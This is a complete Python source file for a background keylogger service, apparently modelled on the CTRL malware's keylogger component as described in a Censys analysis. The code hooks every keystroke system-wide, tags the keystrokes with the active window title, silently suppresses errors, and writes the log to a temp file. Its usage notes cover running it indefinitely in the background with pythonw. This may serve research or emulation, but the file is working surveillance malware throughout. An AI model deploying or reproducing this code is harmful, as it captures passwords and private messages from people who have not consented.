#!/usr/bin/env python3
"""
CTRL Keylogger Service
======================
Background keylogging service using low-level keyboard hook.

Features:
- Captures all keystrokes system-wide
- Runs as background service
- Logs to C:\\Temp\\keylog.txt with timestamps
- Special key handling (Enter, Backspace, Tab, etc.)
- Window title capture (context for keystrokes)

Based on Censys analysis of CTRL keylogger component.

Usage:
    python keylogger.py [--logfile <path>] [--duration <seconds>]
    
    # Run indefinitely
    python keylogger.py
    
    # Run for 60 seconds
    python keylogger.py --duration 60
    
    # Custom log file
    python keylogger.py --logfile C:\\Temp\\captured_keys.txt
"""

import sys
import os
import argparse
import time
import threading
from datetime import datetime

# Platform-specific imports
if sys.platform == "win32":
    try:
        from pynput import keyboard
        PYNPUT_AVAILABLE = True
    except ImportError:
        print("[!] pynput not available. Install with: pip install pynput")
        PYNPUT_AVAILABLE = False
else:
    # Linux keylogging (requires root)
    PYNPUT_AVAILABLE = False

# ──────────────────────────────────────────────────────────────────
# Configuration
# ──────────────────────────────────────────────────────────────────

LOG_FILE = r"C:\\Temp\\keylog.txt" if sys.platform == "win32" else "/tmp/keylog.txt"

# ──────────────────────────────────────────────────────────────────
# Keylogger
# ──────────────────────────────────────────────────────────────────

class Keylogger:
    """Background keylogging service."""
    
    def __init__(self, log_file: str = LOG_FILE):
        self.log_file = log_file
        self.running = False
        self.current_window = ""
        self.key_buffer = []
        self.buffer_lock = threading.Lock()
        
        # Ensure log directory exists
        os.makedirs(os.path.dirname(self.log_file), exist_ok=True)
    
    def start(self, duration: int = 0):
        """
        Start keylogging.
        
        Args:
            duration: Duration in seconds (0 = indefinite)
        """
        if not PYNPUT_AVAILABLE:
            print("[!] Keylogger not available on this platform")
            return
        
        self.running = True
        
        # Log start
        self._log_event(f"[KEYLOGGER STARTED] {datetime.now().isoformat()}")
        
        print(f"[Keylogger] Started (logging to {self.log_file})")
        
        if duration > 0:
            print(f"[Keylogger] Will run for {duration} seconds")
            threading.Timer(duration, self.stop).start()
        else:
            print("[Keylogger] Running indefinitely (Ctrl+C to stop)")
        
        # Start buffer flush thread
        flush_thread = threading.Thread(target=self._flush_buffer_periodically, daemon=True)
        flush_thread.start()
        
        # Start keyboard listener
        with keyboard.Listener(on_press=self._on_key_press) as listener:
            while self.running:
                time.sleep(0.1)
            listener.stop()
        
        # Final flush
        self._flush_buffer()
        self._log_event(f"[KEYLOGGER STOPPED] {datetime.now().isoformat()}")
        
        print(f"[Keylogger] Stopped")
    
    def stop(self):
        """Stop keylogging."""
        self.running = False
    
    def _on_key_press(self, key):
        """Handle key press event."""
        try:
            # Get current active window title (Windows-specific)
            window_title = self._get_active_window_title()
            
            # Log window change
            if window_title != self.current_window:
                self.current_window = window_title
                self._add_to_buffer(f"\\n\\n[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] Window: {window_title}\\n")
            
            # Handle special keys
            if hasattr(key, 'char') and key.char:
                # Regular character
                self._add_to_buffer(key.char)
            else:
                # Special key
                key_name = str(key).replace('Key.', '')
                
                if key_name == 'space':
                    self._add_to_buffer(' ')
                elif key_name == 'enter':
                    self._add_to_buffer('\\n')
                elif key_name == 'tab':
                    self._add_to_buffer('\\t')
                elif key_name == 'backspace':
                    self._add_to_buffer('[BACKSPACE]')
                elif key_name in ['shift', 'shift_r', 'shift_l']:
                    pass  # Don't log shift by itself
                elif key_name in ['ctrl', 'ctrl_r', 'ctrl_l', 'alt', 'alt_r', 'alt_l']:
                    pass  # Don't log modifiers by themselves
                else:
                    self._add_to_buffer(f'[{key_name.upper()}]')
        
        except Exception as e:
            # Silently handle errors
            pass
    
    def _add_to_buffer(self, text: str):
        """Add text to buffer (thread-safe)."""
        with self.buffer_lock:
            self.key_buffer.append(text)
            
            # Flush if buffer is large
            if len(self.key_buffer) > 100:
                self._flush_buffer()
    
    def _flush_buffer(self):
        """Flush buffer to log file (thread-safe)."""
        with self.buffer_lock:
            if self.key_buffer:
                try:
                    with open(self.log_file, 'a', encoding='utf-8') as f:
                        f.write(''.join(self.key_buffer))
                    self.key_buffer.clear()
                except Exception as e:
                    print(f"[!] Error writing to log: {e}")
    
    def _flush_buffer_periodically(self):
        """Periodically flush buffer every 5 seconds."""
        while self.running:
            time.sleep(5)
            self._flush_buffer()
    
    def _log_event(self, message: str):
        """Log an event message."""
        try:
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(f"\\n{message}\\n")
        except:
            pass
    
    def _get_active_window_title(self) -> str:
        """Get active window title (Windows-specific)."""
        if sys.platform != "win32":
            return ""
        
        try:
            import win32gui
            window = win32gui.GetForegroundWindow()
            title = win32gui.GetWindowText(window)
            return title if title else "(No Title)"
        except:
            return "(Unknown)"


# ──────────────────────────────────────────────────────────────────
# CLI
# ──────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="CTRL Keylogger Service",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Run indefinitely
  python keylogger.py
  
  # Run for 60 seconds
  python keylogger.py --duration 60
  
  # Custom log file
  python keylogger.py --logfile C:\\\\Temp\\\\captured_keys.txt
  
  # Background service (Windows)
  pythonw.exe keylogger.py

Note: On Windows, requires pynput library:
  pip install pynput pywin32
"""
    )
    
    parser.add_argument('--logfile', default=LOG_FILE,
                        help=f"Log file path (default: {LOG_FILE})")
    parser.add_argument('--duration', type=int, default=0,
                        help="Duration in seconds (0 = indefinite)")
    
    args = parser.parse_args()
    
    if not PYNPUT_AVAILABLE:
        print("[!] Error: pynput library not available")
        print("    Install with: pip install pynput pywin32")
        sys.exit(1)
    
    keylogger = Keylogger(log_file=args.logfile)
    
    try:
        keylogger.start(duration=args.duration)
    except KeyboardInterrupt:
        print("\\n[*] Stopping keylogger...")
        keylogger.stop()


if __name__ == "__main__":
    main()
